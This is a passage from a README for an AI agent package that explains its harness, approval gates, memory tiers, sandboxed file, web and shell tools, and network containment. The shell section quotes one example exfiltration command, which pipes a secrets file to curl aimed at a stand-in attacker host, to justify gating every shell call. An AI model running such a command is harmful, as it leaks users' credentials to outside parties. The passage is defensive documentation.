# @buildaharness/aielia

A general-purpose, everyday-use AI agent you can hand real, multi-step work to —
research across a list, files to go through, a message to draft and send. It runs
on the full 11-layer harness (`@buildaharness/harness`) every turn, which controls
what it may do, what it may believe, and what a job may cost — light enough for
"what's the weather", and it stages anything that can't be undone (`write_file`,
`run_shell_command`, `send_email`) for your approval. Website: https://myaielia.com.

## Quick start

```bash
npx @buildaharness/aielia
```

The first run asks which AI provider to use (OpenRouter, Anthropic, OpenAI or DeepSeek) and for your API key, which the
provider bills for what you use. Then type what you want done. It asks before it sends email, changes files or runs
commands. To try the apps in a browser first, without a key: [myaielia.com](https://myaielia.com). Alpha.

## Install

```bash
# macOS / Linux — standalone binary, installed to ~/.local/bin (override with AIELIA_INSTALL_DIR)
curl -fsSL https://myaielia.com/install.sh | sh
curl -fsSL https://myaielia.com/install.sh | sh -s -- --force   # replace a non-aielia file at the target path

# Windows (PowerShell) — installs to %LOCALAPPDATA%\Aielia\aielia.exe and adds it to your user PATH
irm https://myaielia.com/install.ps1 | iex                       # set $env:AIELIA_FORCE = '1' first to force

# or from npm (needs Node.js 22 or newer)
npm install -g @buildaharness/aielia
```

There is no standalone binary for ARM Linux (Raspberry Pi, ARM servers): use npm there, with Node.js 22 or newer.

Both installers read the manifest at `https://myaielia.com/aielia-latest.json`, download
the binary for your platform over HTTPS only, verify its SHA-256 against the manifest and
install it; re-running upgrades in place, or says it is already up to date. They refuse
to overwrite an unrelated file (or a symlink, such as an npm-linked `aielia`) without
`--force`. `aielia update` does the same upgrade later (see "Updates and the update check"
below). On the first interactive launch with nothing configured, the CLI asks which
provider to use and for its API key (live-checked with a free read-only call) and saves
the choice to the persisted config; piped/scripted stdin skips this and keeps the
`proxy` default.

## Design

The harness here is a governance and reliability control plane, not just a
bundle of reasoning layers: the agent (the tool-calling loop in
`agent-loop.ts`) proposes what to do, and a mix of harness- and
policy-governed gates decide what's actually allowed to happen — see
ADR-003 (harness consolidation) for the 5-primitive model this
assistant's design is one instance of. **As of 2026-09-06 the tool loop
runs inside the harness by default** (`ASSISTANT_ONE_LOOP`, default
`enabled`): `HarnessRuntime`'s
own `driveMainLoop` calls `AgentLoop`'s tool-calling machinery one iteration
at a time, and the per-tool-call gate composes the harness's own live
`ControlState` with the turn-local one accumulated from this turn's prior
tool outcomes (whichever is more restrictive wins). Setting
`ASSISTANT_ONE_LOOP=disabled` (or `/config set oneLoopMode disabled`) falls
back to the pre-rewire path — the tool loop runs to completion first and the
full `HarnessRuntime` then runs once per turn as bookkeeping over the
finished reply — kept for one rollout window as an escape hatch before the
flag is removed (ADR-003 finding F-6).

Where a heavy autonomous agent decomposes an objective into a multi-task plan,
this assistant treats every chat message as **one objective, one task**. That
keeps `HarnessRuntime.run()` cheap per turn (no LLM calls inside the harness
loop itself — it's synchronous state-machine bookkeeping) while still walking
every layer: World Model, Evidence, Hypothesis, Control State, Planning
(trivial one-task graph), Execution, Verification, Recovery path, Memory
(context compression), Learning (`ExperienceStore`), and the Reviewer Pass +
output validation at the end.

Three things live *outside* a single harness run, deliberately:

- **Conversation history** — each turn's `WorldModel`/`TaskGraph`/etc. are
  scratch state for that turn only, the same way they are for any harness run.
  The transcript is kept in a `MemoryAdapter` (in-memory by default; swap in
  `IndexedDBAdapter` from `@buildaharness/runtime` for browser persistence) and
  fed to the LLM call directly. Alongside every message appended to
  `transcript:<sessionId>`, `PersonalAssistant` also writes a parallel,
  individually-addressable `transcript-msg:<sessionId>:<n>` entry (an
  `IndexedMessage` — see `assistant.ts`) so a search can resolve a hit to the
  one exchange that matched instead of the whole session array. This index is
  derived, not authoritative: `transcript:<sessionId>` remains the one source
  of truth for replay/compaction/export, and index entries are never deleted
  by `transcript-compaction.ts`, so a search can still find something that's
  since aged out of the live (compacted) transcript window. On first
  construction, `PersonalAssistant` also runs a one-off, idempotent
  `backfillMessageIndex()` in the background (not awaited, so it never delays
  the first turn) to index any transcript history that predates this feature.
  `FileSystemAdapter.search()`, `IndexedDBAdapter.search()`, and
  `InMemoryAdapter.search()` all funnel through the same tokenized, graduated
  relevance scorer (`scoring.ts`'s `scoreEntries()`) and are a linear scan over
  every stored entry, not an inverted index — fine at the message volumes a
  single personal-use install accumulates over weeks/months, but expect it to
  get noticeably slower after tens of thousands of messages. The `/search`
  command (see the command table below) is the user-facing entry point:
  `PersonalAssistant.searchTranscript()` scores every stored entry, keeps only
  `transcript-msg:` hits, and returns them ranked, so a real match is never
  pushed out by an unrelated non-transcript entry scoring higher.
- **Risk classification** — the LLM-backed `classifyTurnIntent` call (`turn-intent-classifier.ts`) judges the risk of every turn. (The keyword
  `risk-classifier.ts` was removed 2026-12-09; a durable plan step saved without its own risk level is treated as `HIGH`.)
  A `HIGH` risk turn returns `status: 'needs_approval'`; call
  `turn(message, { approved: true })` to proceed after the caller confirms.
  The same call also produces non-consequential *hints* — decomposition, plan-template match,
  triviality — plus `requiresApproval`/`isAbandonRequest` guesses; those two
  guesses are never trusted directly. `turn-policy.ts`'s
  `evaluateTurnPolicy()`/`evaluateAbandonPolicy()` always recompute the actual
  approval requirement and abandon decision from structural signals
  (`riskLevel`, `isBulkReminderRequest`, `hasActivePlan`) — the classifier's
  hint is one input, never the decision (INV-14). A classifier error or
  unparseable response yields `riskLevel: 'UNKNOWN'`, which the policy always
  routes to `requiresApproval: true`, never a silent low-risk default.
- **Learning across turns** — `ExperienceStore` (strategy weights, learned
  decompositions, recovery sequences) is in-memory by default; swap in
  `DexieExperienceStore` from `@buildaharness/runtime` so it survives a page
  reload.

### Checkpointing and resume

`HarnessRuntime.run()`/`.resume()` are async and can suspend mid-loop, yielding
a serializable `HarnessCheckpoint` after each iteration that makes task
progress. `PersonalAssistant` uses this to survive a crash or reload *during*
a turn, not just between them: every turn writes its checkpoint to a
`checkpointStore` (in-memory by default; swap in `IndexedDBAdapter` for
persistence) keyed by `turn:<sessionId>`, and deletes it once the turn
finishes (normally or via escalation). If `turn()` is called again for a
session that still has a leftover checkpoint — because the previous call never
reached that cleanup — it resumes the interrupted harness run instead of
silently starting over.

Net effect: one real LLM call per ordinary turn, zero for a blocked one, and
every layer of the harness touched on the ones that do run — matching what
[myaielia.com/harness-comparison](https://myaielia.com/harness-comparison)
calls out as missing from Hermes Agent, Kilo Code, and OpenClaw: none of them
ships a formal Control State resolver *and* a Reviewer/output gate together.
<!--
  Last verified against the live page 2026-07-14: it still shows all three as
  "○ Not described" for a tiered Control State resolver, and states "0/3 ship
  a formal output/reviewer-pass quality gate before a reply goes out." That
  page is external to this repo (not vendored here), edited independently of
  this package, and its specific figures (CVE/CVSS numbers, malicious-skill
  counts, etc. elsewhere on the page) have already changed at least once —
  re-check this exact claim by hand whenever the comparison page is next
  revised, since nothing in this repo will catch it drifting silently.
-->

#### Recovering a stuck checkpoint

Resuming a leftover checkpoint can itself fail — most often because whatever
crashed the process partway through a turn crashes again identically on
replay. `PersonalAssistant` tracks failed resume attempts per session
(persisted, so it survives the crash too) and, after 2 in a row for the same
checkpoint, discards it automatically and starts that turn fresh instead of
retrying forever — a `checkpoint_discarded` trace event marks when this
happens. `clearCheckpoint(sessionId)` / `getCheckpointStatus(sessionId)` give
a caller (the CLI's `/checkpoint` / `/checkpoint clear`, see "REPL commands"
below) an explicit, scoped way to inspect or discard a checkpoint by hand
without waiting for that automatic cap, and without the collateral damage of
`clearSession()` (`/clear`/`/new`), which also wipes the session's transcript,
facts, and plan — previously the only in-product recovery option, short of
moving `checkpointStore`'s whole backing directory aside by hand.

### The new memory (`memoryEngine: package`, off by default)

Facts can be kept and judged by [`@buildaharness/memory`](../memory/README.md) instead of Aielia's own lists:

In the browser and desktop apps: Settings → Memory engine → How facts are kept. In the terminal:

```
/config set memoryEngine package        # or ASSISTANT_MEMORY_ENGINE=package
```

- On first use, today's facts, pending guesses, replaced and rejected facts and the forgotten list are copied across.
  The old lists are left in place, so `classic` still works; what you learn afterwards is only in the new store, and what
  you forget or reject is removed from both.
- The store is `memory.db` (SQLite, in the data folder) for the CLI, which then needs Node 22.13 or later, and an
  IndexedDB database in the browser and desktop apps.
- After each turn the model reads what you said, in the background: one or two extra calls per turn, counted in `/cost`
  and stopped by a spend limit.
- A later statement replaces an earlier one, and a guess waits for `/memory confirm`, as before. Consolidation, the
  post-turn reviewer and digest fact proposals are not used: the new memory does that work.
- The "this seems to conflict with something you told me earlier" notice can still appear: the harness raises it,
  whichever memory is used, including for a change you state plainly, such as a move.
- Reminders, session digests, `/memory off` and the facts block in the prompt are unchanged.

### Memory tiers

`fact-extraction.ts`'s `MemoryTier` type (`'episodic' | 'semantic' |
'procedural' | 'preference' | 'commitment' | 'identity'`) is a real,
structurally-enforced classification — not just a naming convention — layered
on top of the stores that already exist (Phase E of the harness consolidation
plan, `criticism001` #8 / `criticism002` #6: "transcript ≠ memory"). Every
`UserFact` a turn captures gets routed to exactly one tier by `tierForFact()`,
and `TIER_RULES` fixes each tier's allowed provenance, retention, and whether
contradiction detection considers it:

| Tier | Answers | Allowed `FactSource` | Retention | Contradiction-checked | Where it lives |
|---|---|---|---|---|---|
| **Episodic** | "What was said or mused, unconfirmed?" | any | session | no | `facts:<sessionId>`, plus `episodic:<sessionId>` session digests when `AUDIT_EPISODIC_DIGEST` is on (see below) — also every `model_inferred`/`observed` `UserFact` lands here regardless of its `durable` bit; an unconfirmed model guess is never Knowledge |
| **Semantic** | "What's currently stated as true?" | `user_asserted`, `externally_verified` | durable (by tier policy) | yes | `facts:<sessionId>` or `facts:durable`, depending on the existing promotion policy (`durable` bit) — the tier a fact belongs to and whether it's actually promoted are tracked separately today |
| **Identity** | "Who is this?" (name, "call me X") | `user_asserted` | durable | yes | `facts:durable` |
| **Preference** | "What does the user want?" (stated preference) | `user_asserted` | durable | yes | `facts:durable`; a *configured* preference (backend, model, `enableShell`) is separately `AssistantConfig` (`config.ts`), not a `UserFact` at all |
| **Procedural** | "What worked before?" | none — no `UserFact` is ever tagged `procedural` | durable | no | `ExperienceStore` / `DexieExperienceStore` — strategy weights, learned decompositions, recovery sequences |
| **Commitment** | "What's pending?" | none — no `UserFact` is ever tagged `commitment` | durable | no | `reminderStore` |

`procedural` and `commitment` having an empty `allowedSources` is
structural, not just documented: no `UserFact` — and therefore nothing a
model or the user merely *said* — can ever populate the Experience or
Commitment stores through `tierForFact()`. That's the enforced half of
**INV-16** ("no Experience-tier entry is readable as a Knowledge belief");
the other half is that `isKnowledgeTier()` only returns true for `semantic`,
`identity`, and `preference` — episodic entries, procedural weights, and
commitments never enter contradiction detection as if they were beliefs.

**Episodic memory has a store and a writer, on by default.** `AUDIT_EPISODIC_DIGEST` is on (since 2026-11-20; `=0` turns it off; the
cross-session set improved on two seeds), so the assistant writes one short handoff digest per session (objective, what was done,
decisions, open items, next step) at the session edge (`/new`, exit), never
inside a turn, to `episodic:<sessionId>`. A second use of the same writer runs
just before transcript compaction drops old messages, so facts in those
messages are queued for confirmation instead of being lost. Digests are kept
apart from durable facts and are never injected into the prompt: they reach the
model only through the read-only `recall_memory` tool (`AUDIT_RECALL_TOOL`, off
by default), which returns an index of recent digests and then one digest by id,
wrapped as untrusted context. The model picks which digest to open; there is no
keyword search. Digest text passes the same secret judgement as any other
memory write, and a digest can never populate a Knowledge tier (the extended
INV-16: a non-user origin is episodic only). Digests are kept for a retention
window (default 90 days, `AUDIT_EPISODIC_RETENTION_DAYS`) and are covered by
`/memory forget` and `/memory export`. `/new` keeps durable facts as before, plus digests. It adds one bounded, fail-open model call per session edge.

Related write-path controls: `AUDIT_MEMORY_BUDGETED_RENDER` is **on by default**
(character-budgeted, priority-ordered facts block with keyed supersession, so a
corrected fact replaces the old one; `=0` restores the old 20-fact slice; budget
`memoryBudgetChars`, default 4000). In a six-week corrections scenario it fixed a
stale-fact failure on 3 of 3 seeds. Off by default: `AUDIT_MEMORY_WRITE_GATE`
(semantic secret redaction and instruction-shaped-text flagging before a fact is
promoted; a missing judgement means the fact is not promoted; no outcome
difference was seen because the base model already resisted the planted secret),
`AUDIT_MEMORY_AUDIT_LOG` (`/memory history`, `/memory undo <seq>`),
`AUDIT_MEMORY_REVIEWER` (post-turn reviewer; its writes are staged for
`/memory confirm` unless `memoryWriteMode` is `auto`) and
`AUDIT_MEMORY_CONSOLIDATION` (staged merge and archive proposals; not measured as
an outcome). Known gaps: the model sometimes keys the same attribute two ways, so
a correction can miss the old fact, and a natural-language "forget that" request
is staged for approval rather than applied.

The conversation transcript itself (`transcript:<sessionId>`, "what was
said" verbatim) and a single turn's `AnswerClaim` (evidence vs. claim for one
reply, see below) sit outside this tier system — they're the raw material a
tier's `UserFact`s get extracted *from*, not memory tiers themselves.

`fact-extraction.ts`'s `TIER_RULES`/`tierForFact()`/`isKnowledgeTier()` are
the canonical reference — update the doc comments there rather than
re-deriving the mapping if it changes.

## Usage

```ts
import { LLMClient } from '@buildaharness/runtime'
import { PersonalAssistant } from '@buildaharness/aielia'

const assistant = new PersonalAssistant({
  llmClient: new LLMClient({ proxyUrl, authToken }),
})

const result = await assistant.turn('What time zone is Tokyo in?')
// { status: 'ok', reply: '...', riskLevel: 'LOW', controlState: {...}, stepsUsed: 1 }

const gated = await assistant.turn('Send an email to my boss saying I quit.')
// { status: 'needs_approval', reason: '...', riskLevel: 'HIGH' } — no LLM call made

await assistant.turn('Send an email to my boss saying I quit.', { approved: true })
// proceeds and runs the harness normally
```

In a browser, use `PersonalAssistant.create()` instead of `new PersonalAssistant()`
to default transcript, learning, and checkpoint storage to their IndexedDB/Dexie-backed
implementations, so all three survive a page reload:

```ts
const assistant = await PersonalAssistant.create({
  llmClient: new LLMClient({ proxyUrl, authToken }),
})
```

`create()` only supplies a default for storage the caller didn't already pass
in — outside a browser it falls back to the same in-memory defaults as the
plain constructor *unless* the caller passes its own `memory`/`experienceStore`/
`checkpointStore`, which is exactly what the CLI and the Tauri desktop app do
(see "Front ends" below) to get real persistence without either of them
needing a browser.

## Front ends

Three front ends share this one package and harness underneath — none is more
"real" than the others, and each picks the storage backend that fits where it
runs:

| Front end | Where | Storage |
|---|---|---|
| This package's `PersonalAssistant` class | Any Node/browser code | In-memory by default; bring your own `MemoryAdapter`/`ExperienceStore` |
| CLI (`cli.ts`, below) | Terminal | `FileSystemAdapter`/`FileSystemExperienceStore` (`@buildaharness/runtime`) over `node:fs/promises`, under `~/.buildaharness/personal-assistant/` |
| `@buildaharness/chat-ui` | Browser | `IndexedDBAdapter`/`DexieExperienceStore` via `PersonalAssistant.create()` (best-effort — see `packages/runtime/README.md`'s persistence section) |
| `@buildaharness/desktop` | Native window (Tauri, wraps chat-ui) | Same `FileSystemAdapter`/`FileSystemExperienceStore` classes as the CLI, but over `@tauri-apps/plugin-fs` instead of `node:fs`, under `appLocalDataDir()` |

The same build also holds further screens, over the same package: **Aielia Write** (writing an article with Aielia beside
it, alpha: it tracks the article's claims and their sources, verifies them against web pages, code files and repositories,
and only changes the text as suggestions you accept; logic in `src/writer/`), **Email**, **Plan** and **Routines** (in
development). The desktop app switches between them from the drop-down after "Aielia" in its title. See
`packages/chat-ui/README.md`.

Both filesystem backends are the *same* `FileSystemAdapter`/`FileSystemExperienceStore`
classes — see `packages/runtime/README.md`'s "Filesystem-backed storage"
section for how the file-I/O seam that makes that possible works.

Chat-ui and the desktop app have GUI equivalents for most REPL commands (New chat, Undo, Search in the Chats list, the
Memory and Goals tabs, and Settings for configuration, diagnostics and downloading the conversation). The shared
formatters (`formatMemorySummary`, `formatCostSummary`, `formatDoctorReport`, `formatTranscriptMarkdown`,
`estimateCostUsd`) keep both showing the same data. The apps can also save a conversation or the memory as PDF, Word, a web
page or Markdown, and import a conversation or a memory export; see `packages/chat-ui/README.md`'s "Saving and importing".

## File access via tools

`PersonalAssistant` can give the model real `read_file`/`list_directory`/`write_file`
tools, scoped to a single sandboxed workspace directory, by passing a `fileTools`
option:

```ts
const assistant = new PersonalAssistant({
  llmClient,
  fileTools: { backend, workspaceRoot: '/path/to/workspace' }, // any FsBackend — node:fs/promises, @tauri-apps/plugin-fs, etc.
})
```

Absent by default — without it, `turn()` behaves exactly as before this option
existed (a single plain chat call, no tools).

Every path a tool call requests is resolved and validated against `workspaceRoot`
before any I/O: `../` traversal, an absolute path outside the root, and a symlink
*inside* the root that points outside it are all rejected (see `file-tools.ts`'s
`resolveInWorkspace`/`assertRealPathInWorkspace`). A rejected or errored tool call
is reported back to the model as a clear decline, never a silent no-op dressed up
as success.

**`write_file` never executes inline.** It always stages a proposal — `{ kind:
'write', path, content, stagedAt }` — as JSON under
`<workspaceRoot>/.pending-actions/<id>.json`, and the turn returns
`status: 'needs_approval'` with a `pendingActionId` (and `pendingActionKind:
'write'`), the same shape `needs_approval` already has for a HIGH-risk message,
just triggered by the tool call itself rather than a regex over the user's
words (a request like "organize my notes into a summary file" doesn't trip the
message-level risk gate, yet it performs a real write once the model decides to
call `write_file`). Resume it by ID rather than re-asking the model:

```ts
const staged = await assistant.turn('Summarize this into notes.md')
// { status: 'needs_approval', reason: '...', pendingActionId: '...', pendingActionKind: 'write' }

await assistant.turn('Summarize this into notes.md', { approved: true, pendingActionId: staged.pendingActionId })
// applies the exact staged content directly via FsBackend — no second LLM call
// { status: 'ok', reply: 'Wrote "notes.md".' }
```

Declining (`{ approved: false, pendingActionId }`) discards the staged record
without writing. A pending action left over from a crashed/abandoned turn sits
in `.pending-actions/` — harmless (never applied without an explicit
`approved: true` with the matching ID), and swept on the next startup unless a
session still has a resumable checkpoint (`sweepAbandonedPendingActionsOnStartup`). This same
staging record shape (a `kind` discriminator) is shared with `run_shell_command`
(see "Shell access via tools" below) and `send_email`.

### `send_email` — a real "effect" tool behind the gate

The flagship demo ("send an email to my boss saying I quit") only means
something if there's an actual send behind the approval. Pass `actionTools` with
a delivery transport and the model gets a `send_email` tool staged exactly like
`write_file` — it can only ever *propose* a recipient/subject/body; the message
is delivered only after `{ approved: true, pendingActionId }`, through the
injected transport, never by the model.

```ts
import { PersonalAssistant, createResendSender } from '@buildaharness/aielia'
// or: import { createSmtpSender } from '@buildaharness/aielia'

const assistant = new PersonalAssistant({
  llmClient,
  actionTools: {
    backend, workspaceRoot,
    sendEmail: createResendSender({ apiKey: process.env.RESEND_API_KEY!, from: 'me@example.com' }),
  },
})

const staged = await assistant.turn('Email my boss that I quit.')
// { status: 'needs_approval', pendingActionKind: 'email', reason: 'To: … / Subject: … / …' }
await assistant.turn('Email my boss that I quit.', { approved: true, pendingActionId: staged.pendingActionId })
// delivers the exact staged message; { status: 'ok', reply: 'Sent the email to …' }
```

In the CLI, set `enableEmail` + `emailProvider` (`resend` or `smtp`) + `emailFrom`
and the provider credentials via `/config` or `ASSISTANT_EMAIL_*` /
`ASSISTANT_SMTP_*` env vars. Without a transport configured, no `send_email` tool
exists — the model can't propose what it can't be given.

Both backends enforce the same "never write inline" rule, by different
mechanisms:

- **Proxy/Anthropic backend** (`LLMClient`): `PersonalAssistant`'s tool loop
  (bounded by `maxSteps`, default 15, minus a few steps held back for recovery) calls `callChatStructured` directly, executes
  non-mutating tool calls for real, and intercepts `write_file` itself before
  it ever reaches `file-tools.ts`'s staging code.
- **Claude CLI backend** (`ClaudeCliLLMClient`): Claude Code's own agentic loop
  calls a `file-tools` MCP server (`file-tools-mcp-server.mjs`) autonomously
  within a single `claude -p` invocation — there's no outer TS loop to
  intercept each call, so the gate lives inside the MCP server's `write_file`
  handler instead, which stages exactly the same `.pending-actions/<id>.json`
  record. `ClaudeCliLLMClient` still always passes `--tools ""` (Claude Code's
  own built-in Read/Write/Bash stay off) and adds `--mcp-config`,
  `--strict-mcp-config` (ignore any ambient project `.mcp.json`), and
  `--dangerously-skip-permissions` (headless `-p` mode has no way to answer an
  interactive tool-permission prompt) only when `fileTools` or `shellTools` is
  configured.

v1 is deliberately read/list/write only — no delete/move tool (higher
consequence than a write, no "undo" via re-approval). One workspace root per
assistant instance; no multi-root or per-request override. File tools need a
real workspace directory, so they are CLI/desktop-only; chat-ui's approval card
(with the exact change shown) is what resolves a staged write or shell command
on the desktop build.

## Clarifying questions

Beyond the write/shell/email approval gate above, `turn()` can also pause to ask the user a
*structured, multi-option* clarifying question instead of guessing or halting with a bare error —
"which deploy target?" with concrete choices, not a free-text `missing_info` escalation. This is
off by default; see "Enabling it" below.

When the harness raises an escalation whose `SurfaceBlocker` carries a populated `questions` batch
(1–4 questions, each with 2–4 options plus an automatic free-text "Other"), and the effective ask
mode (see below) is enabled, `turn()` returns `status: 'needs_clarification'` with a
`pendingClarificationId` and the `questions` array, instead of the terminal `status: 'escalated'`,
`reply: null` shape that same blocker would otherwise produce:

```ts
const staged = await assistant.turn('Deploy the app.')
// { status: 'needs_clarification', pendingClarificationId: '...',
//   questions: [{ id: '...', question: 'Which deploy target?', options: [...] }] }

await assistant.turn('Deploy the app.', {
  pendingClarificationId: staged.pendingClarificationId,
  clarificationAnswer: { answers: [{ questionId: '...', kind: 'selected', selectedLabels: ['staging'] }] },
})
// resumes the exact same harness run from its checkpoint with the answer folded in — no
// re-derivation, no second "what did you mean" LLM call
// { status: 'ok', reply: 'Deployed to staging.' }
```

Like `pendingActionId`, this is checkpoint-and-resume under the hood, not a literal blocking call:
the harness run is checkpointed at the escalation point (reusing the same crash-mid-turn machinery
"Checkpointing and resume" above describes) and resumed by ID, never by asking the model to guess
again. If more than 4 questions are genuinely material at once, the caller that raised the
escalation batches the top 4 and defers the rest — a deferred question only comes back as a
follow-up `needs_clarification` batch if it's still unresolved once the first batch's answers are
folded in, resolved through this exact same path.

Two kinds of sites can raise a `questions` batch: the Trajectory Supervisor's `ASK_USER` directive
(see ADR-005 — the supervisor is on by default in Aielia;
`HARNESS_TRAJECTORY_SUPERVISOR=0` turns it off) and a handful of deterministic sites with a genuinely
enumerable option set, e.g. a batch-research budget running out ("continue with N more steps" /
"stop and summarize" / "let me clarify the goal"). A site with no discrete option set keeps
today's plain `missing_info` halt unchanged — this mechanism never forces a multiple-choice
question where the honest answer is open-ended.

**Enabling it.** Off by default (`askMode: 'disabled'`, matching `DEFAULT_ASK_MODE` in
`ask-mode-flag.ts`) — with it off, every escalation stays on today's plain `escalated`/
`reply: null` path, byte-for-byte. Turn on with the `ASSISTANT_ASK_MODE=enabled` env var,
`/config set askMode enabled` in the CLI, `VITE_ASSISTANT_ASK_MODE=enabled` at chat-ui's build
time, or a per-`turn()` `{ askMode: 'enabled' }` override — following `oneLoopMode`'s exact
env/build-time/per-call chain. The effective mode is always the most restrictive of (global
config, per-session override, per-call-site opt-out): a narrower scope can turn structured
questions off even when a broader one left them on, never the reverse. See
ADR-006 for the full design and why the default hasn't
flipped to `'enabled'` yet — the mechanism and its conformance suite are done, but the benchmark
run that would justify the flip hasn't happened.

## Web access via tools

`web_search`/`fetch_url` are read-only — same trust tier as `read_file`/
`list_directory` — so both execute for real immediately, with **no human
approval step**, via a `webTools` option. "No human approval" doesn't mean
unchecked: every read-only call, on either backend, is checked against a
live, turn-scoped `ControlState` (deterministic ALLOW/DENY/REQUIRE_APPROVAL,
built from how earlier tool calls the same turn went) before it runs — a
developing failure pattern can trip a real deny mid-turn. On the proxy
backend this happens directly in `AgentLoop.runToolIterations`
(`checkToolPolicy()` → `tool-policy.ts`'s `evaluateToolPolicy()`); on the
claude-cli backend, where tool calls would otherwise resolve invisibly
inside the `claude` subprocess, `ClaudeCliLLMClient`'s `startToolGateServer()`
opens an ephemeral loopback socket before each `callChatStructured` call and
the MCP server's `requestToolGate()` blocks on it before executing — a deny
comes back as an MCP tool error the model sees in its own conversation, and
both sides fail *open* (allow), never closed, on a dead connection or an
unparseable response. `write_file`/`run_shell_command`/`send_email` are
untouched by this mechanism — they keep staging unconditionally, as below.

```ts
const assistant = new PersonalAssistant({
  llmClient,
  webTools: { search: (query) => braveSearch(query, apiKey) }, // any WebSearchResult[]-returning function
})
```

`WebToolsContext.search` has no built-in default (the caller supplies a real
backend, an API client, etc.) — `braveSearch` (from `@buildaharness/runtime/web`,
re-exported here) is a ready-made one, wired in by the CLI when `ASSISTANT_ENABLE_WEB=1` is set (on the
`claude-cli` backend the same one runs inside the file-tools MCP server, since
that backend's tools can't take an injected function):

- `braveSearch` — queries the [Brave Search API](https://api.search.brave.com/app/keys),
  the only backend this app offers. Requires `BRAVE_SEARCH_API_KEY` (see
  below). A prior keyless DuckDuckGo-HTML-scraping backend was removed:
  DuckDuckGo's HTML endpoint resets the TLS connection outright for any
  non-browser client — a block beneath the HTTP layer no request header or
  retry can work around.

Both `web_search` and `fetch_url` results are wrapped in
`<untrusted_external_content>` (with a warning prefix if the semantic injection
check, `AUDIT_LLM_INJECTION_DETECT`, default on, flags instruction-shaped text) before they reach the model — see
`trust-tagging.ts` — since this is content the assistant does not vouch for.

**`fetch_url` refuses to fetch a private, loopback, or link-local network
target.** Before issuing any request it resolves the target hostname and
rejects loopback/RFC1918-private/link-local/cloud-metadata addresses
(`169.254.169.254` included) — re-checked on every redirect hop, since a public
URL can 302 to a private one. A blocked target raises a `PrivateNetworkTargetError`,
reported back to the model as a tool error, never a silent no-op. This is a
DNS-resolution-based application check, not a network-level policy — not a
substitute for a network-isolated environment if that's a hard requirement.

Independent of `fileTools`/`shellTools` — a caller can enable web access
without ever exposing the filesystem or shell.

## Batch research budget

> **Off by default.** Turn it on with the `batch_research` layer setting or `AUDIT_BATCH_RESEARCH=1`. Real-model
> recall of the detection has not been measured.

The flat `maxSteps` cap that governs an ordinary chat turn (see below) doesn't
know the difference between a one-question turn and a turn asking for the same
lookup across many items — a 7-item batch and a 1-item question get the same
budget. With batch research on and `webTools` configured, the turn classifier
also reports which lookup targets the user listed (`batchItems`).
`readBatchRequest` (`batch-request.ts`) keeps only items copied from the message,
needs at least 3, and routes the turn through a separate, self-calibrating
budget. No word list or text heuristic decides it. Anything else (open-ended
discovery, a list already mid-`HarnessRuntime` plan run) falls straight through
to the flat loop, unchanged.

Once triggered, `runBatchToolLoop` resolves each item in **its own bounded
sub-loop**, never a shared pool:

- **Probe phase** — the first 1–2 items (whichever leaves at least one item
  unprobed) resolve against a generous fixed cap, and their real cost
  calibrates a per-item budget (`trimmedAverage` of calls-per-item, floored so
  one suspiciously cheap item can't starve the rest, with slack headroom on
  top) for every item after them — recalibrated again after each one resolves,
  not frozen at the initial estimate.
- **Per-item dead-end window** — each item tracks its own trailing window of
  `classifyToolYield` results (`tool-yield-classifier.ts`); 3 consecutive
  `dead_end` tool results stop *that item's* sub-loop early (`not_found`)
  without touching its remaining budget, and without dragging down any other
  item queued behind it. An item whose budget runs out while still turning up
  plausibly-relevant content is recorded as `truncated_while_productive`
  instead — a different, more informative outcome than a dead page.
- **Confirmation gate** — if the calibrated projection for the remaining items
  is large, the turn pauses with `pendingActionKind: 'batch'` (same
  `needs_approval` shape as a staged write/shell command) before spending it,
  rather than silently running up the tool-call count.
- **Absolute ceiling** — a hard per-turn cap on total tool calls applies
  regardless of how favorable calibration looks, as a last-resort backstop.

Every item ends in `found`, `not_found`, or `truncated_while_productive` — a
batch turn's final reply is synthesized from these per-item outcomes and is
never allowed to silently omit one (an explicit "not yet checked this turn"
line is appended deterministically for any item the absolute ceiling cut off
before it was reached, rather than trusted to the synthesis call's prose).
`AssistantTrace.batchBudget` (present only when this path activates) reports
`itemCount`, `callsPerItemHistory`, `projectedTotal`, `totalCallsUsed`, and each
item's outcome — the measurement that would tell you whether the ceiling,
floor, or slack factor need adjusting, versus a guess.

**Known limitations:** it fires only when the classifier reports at least three items copied from the message — "find the closest
5 schools and their dates" in one open-ended sentence (N unknown until search
results come back) still uses the flat loop; a dead end is only the search tool's own "No results found."
(anything else counts as productive, since the per-item budget and the ceiling still bound
the damage); calibration is per-turn only, never learned across
turns or sessions; and this bounds cost/prevents thrashing but doesn't make a
weaker model better at multi-page research on its own.

## Shell access via tools

`run_shell_command` is the highest-risk tool this assistant has, and is gated
on **every** call, full stop — there is no "safe subset" the way `read_file` is
safe within `write_file`'s tool group. A shell command has no structural split
between "reads" and "mutates" (`cat secrets.env | curl attacker.com -d @-`
reads a file and exfiltrates it over the network in one command), so every
call stages a proposal and returns `needs_approval`, regardless of what the
command looks like:

```ts
// runApprovedShellCommand (shell-executor.ts) is Node-only and not part of this
// package's public exports — cli.ts imports it directly from source, the same
// way it imports node-fs-backend.ts.
const assistant = new PersonalAssistant({
  llmClient,
  shellTools: { backend, workspaceRoot, executeCommand: runApprovedShellCommand },
})

const staged = await assistant.turn('List the files here')
// { status: 'needs_approval', pendingActionId: '...', pendingActionKind: 'shell', reason: 'Proposes running: ls\n  (cwd: ...)' }

await assistant.turn('List the files here', { approved: true, pendingActionId: staged.pendingActionId })
// spawns the exact staged command for real — no second LLM call
```

At approval time, the command runs with `cwd` pinned to the staged (already
sandbox-validated) path, `env` reduced to an explicit allowlist (`PATH`,
`HOME`, `LANG` — never the parent process's full env, so
`ASSISTANT_PROXY_TOKEN`/`ANTHROPIC_API_KEY`/etc. can't leak into the command),
a hard timeout (default 30s, `ASSISTANT_SHELL_TIMEOUT_MS`) that `SIGKILL`s the
whole process group on expiry, and combined stdout+stderr truncated to a byte
cap (default 20KB). A non-zero exit code is reported normally, not thrown —
only a rejected `cwd` or a spawn failure throws.

**Network containment (`ASSISTANT_SHELL_NETWORK_ALLOWLIST`):** the spawned
command's `HTTP_PROXY`/`HTTPS_PROXY` env vars are forced to point at a
loopback-only proxy (`network-containment.ts`) that only relays a request
whose target host matches an entry in `shellNetworkAllowlist` (exact match or
subdomain — comma-separated hostnames via the env var, e.g.
`ASSISTANT_SHELL_NETWORK_ALLOWLIST=api.example.com,registry.npmjs.org`).
**Undefined/empty denies all network access** from an approved shell
command — the safe default, since no host is a legitimate target until the
user opts one in. This is a Node-level restriction, not an OS sandbox: it
